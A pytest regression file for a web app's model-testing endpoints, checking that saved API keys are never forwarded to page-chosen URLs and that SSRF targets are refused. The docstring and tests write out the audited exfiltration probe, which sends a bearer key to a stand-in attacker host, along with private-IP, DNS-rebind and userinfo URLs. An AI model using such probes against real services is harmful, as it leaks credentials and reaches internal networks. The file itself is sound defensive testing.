"""WEBCLI-01 regression: no key leaves for a destination config didn't choose.

Audit probe (docs/audit/subreports/05-web-cli-security.md): with the default
empty allowlist, /api/test-model happily forwarded the active (or a saved)
key to any https URL the page supplied --

    destination= https://attacker.invalid/v1/chat/completions
    authorization= Bearer sk-active-demo

-- and both outbound routes doubled as an SSRF primitive with no private-IP
resolution check and redirect following on by default. The gates here pin
the new contract: pairing first (server-vouched keys stay on their own
origin), then destination safety for page-chosen URLs (public-or-allowlisted
https, loopback/allowlisted http, no redirects, no userinfo).
"""
import socket

import pytest

from test_web import (  # noqa: F401  (shared web harness: fixtures + CSRF)
    _post_json, app_ctx, auth_client, client)

import lazarus.web.app as web_app


class _FakeResponse:
    def __init__(self, payload, status_code=200):
        self._payload = payload
        self.status_code = status_code

    def json(self):
        return self._payload


def _spy(monkeypatch, method="post"):
    """Record every outbound call the route would make; return the record."""
    seen = {}

    def fake(url, headers=None, **kw):
        seen["url"] = url
        seen["auth"] = (headers or {}).get("Authorization")
        seen["kw"] = kw
        payload = ({"choices": [{"message": {"content": "ok"}}]}
                   if method == "post" else {"data": [{"id": "m1"}]})
        return _FakeResponse(payload)

    monkeypatch.setattr(web_app.requests, method, fake)
    return seen


# ===== gate 1: pairing -- server-vouched keys never reach a client URL =====

def test_active_key_refused_for_client_supplied_https(auth_client, app_ctx,
                                                      monkeypatch):
    """The audit's exact probe, https flavour: empty api_key used to fall
    back to the active key and post it straight to the attacker's origin."""
    _, cfg, _ = app_ctx
    cfg.data["api"].update(url="https://ok.example/v1",
                           key="sk-active-demo", model="model-ok")
    cfg.save()
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://attacker.invalid/v1"}).get_json()
    assert body["ok"] is False
    assert "کلید" in body["error"]
    assert seen == {}


def test_saved_key_refused_when_entry_has_no_own_url(auth_client, app_ctx,
                                                     monkeypatch):
    """model_index + a saved entry without a url used to inherit the page's
    URL while still spending the saved key: the same exfil, one hop over."""
    _, cfg, _ = app_ctx
    cfg.data["api"].update(url="https://active.example/v1", key="sk-active")
    cfg.data["models"] = [{"name": "m", "url": "", "key": "sk-saved"}]
    cfg.save()
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://attacker.invalid/v1",
                       "model_index": 0}).get_json()
    assert body["ok"] is False
    assert seen == {}


def test_active_key_may_test_its_own_config_origin(auth_client, app_ctx,
                                                   monkeypatch):
    """A page echoing the operator's configured URL back is not an attack:
    same origin as the entry the key already lives with, so the "test my
    saved settings" flow keeps working with an empty allowlist."""
    _, cfg, _ = app_ctx
    cfg.data["api"].update(url="https://ok.example/v1", key="sk-active-demo")
    cfg.save()
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://ok.example/v1"}).get_json()
    assert body["ok"] is True
    assert seen["url"] == "https://ok.example/v1/chat/completions"
    assert seen["auth"] == "Bearer sk-active-demo"


# ===== gate 2: destination safety for page-chosen URLs =====

def test_pasted_key_public_https_allowed_without_redirects(auth_client,
                                                           monkeypatch):
    """The endpoint's reason to exist: testing a fresh provider with the
    key pasted into the same request. Redirects stay off -- a 302 must not
    smuggle the Authorization header to a second origin."""
    monkeypatch.setattr(web_app, "_host_resolves_public", lambda host: True)
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://fresh-provider.example/v1",
                       "api_key": "sk-pasted"}).get_json()
    assert body["ok"] is True
    assert seen["auth"] == "Bearer sk-pasted"
    assert seen["kw"].get("allow_redirects") is False


def test_https_to_private_and_loopback_ips_refused(auth_client, monkeypatch):
    """SSRF half, literal-address flavour: no DNS needed to refuse these."""
    seen = _spy(monkeypatch)
    for bad in ("https://127.0.0.1:8080/v1", "https://192.168.1.50/v1",
                "https://10.0.0.7/v1", "https://169.254.1.1/v1",
                "https://[::1]/v1"):
        body = _post_json(auth_client, "/api/test-model",
                          {"api_url": bad,
                           "api_key": "sk-pasted"}).get_json()
        assert body["ok"] is False, bad
    assert seen == {}


def test_https_host_resolving_private_refused(auth_client, monkeypatch):
    """SSRF half, DNS flavour: a public-looking hostname that resolves into
    RFC1918 space gets the same refusal (fail-closed)."""
    def fake_getaddrinfo(host, *a, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.1.2.3", 0))]

    monkeypatch.setattr(web_app.socket, "getaddrinfo", fake_getaddrinfo)
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://rebind.example/v1",
                       "api_key": "sk-pasted"}).get_json()
    assert body["ok"] is False
    assert "خصوصی" in body["error"]
    assert seen == {}


def test_unresolvable_https_host_refused(auth_client, monkeypatch):
    """Resolution failure is a refusal, never a shrug."""
    def boom(*a, **kw):
        raise OSError("offline")

    monkeypatch.setattr(web_app.socket, "getaddrinfo", boom)
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://darkforest.example/v1",
                       "api_key": "sk-pasted"}).get_json()
    assert body["ok"] is False
    assert seen == {}


def test_allowlisted_https_host_skips_resolution(auth_client, app_ctx,
                                                 monkeypatch):
    """The operator's vouching is the point of the allowlist: hosts named
    there are exempt from the public-IP check (a DNS-rebinding residual is
    documented on the finding)."""
    _, cfg, _ = app_ctx
    cfg.data["api_url_allowlist"] = ["api.openai.com"]
    cfg.save()
    probed = []
    monkeypatch.setattr(web_app, "_host_resolves_public",
                        lambda host: probed.append(host))
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://api.openai.com/v1",
                       "api_key": "sk-x"}).get_json()
    assert body["ok"] is True
    assert probed == []


def test_userinfo_in_url_refused(auth_client, monkeypatch):
    """user:pass@host rebinds whose server the operator thinks they named."""
    seen = _spy(monkeypatch)
    body = _post_json(auth_client, "/api/test-model",
                      {"api_url": "https://attacker@ok.example/v1",
                       "api_key": "sk-x"}).get_json()
    assert body["ok"] is False
    assert seen == {}


def test_fetch_models_refuses_private_https_and_ships_no_redirects(
        auth_client, monkeypatch):
    """fetch-models only ever spends pasted keys, but the SSRF half and the
    redirect rule bind it exactly the same."""
    seen = _spy(monkeypatch, method="get")
    body = _post_json(auth_client, "/api/fetch-models",
                      {"api_url": "https://192.168.1.50/v1",
                       "api_key": "sk-x"}).get_json()
    assert body["models"] == [] and body.get("error")
    assert seen == {}

    monkeypatch.setattr(web_app, "_host_resolves_public", lambda host: True)
    body = _post_json(auth_client, "/api/fetch-models",
                      {"api_url": "https://public.example/v1",
                       "api_key": "sk-x"}).get_json()
    assert body["models"] == ["m1"]
    assert seen["kw"].get("allow_redirects") is False
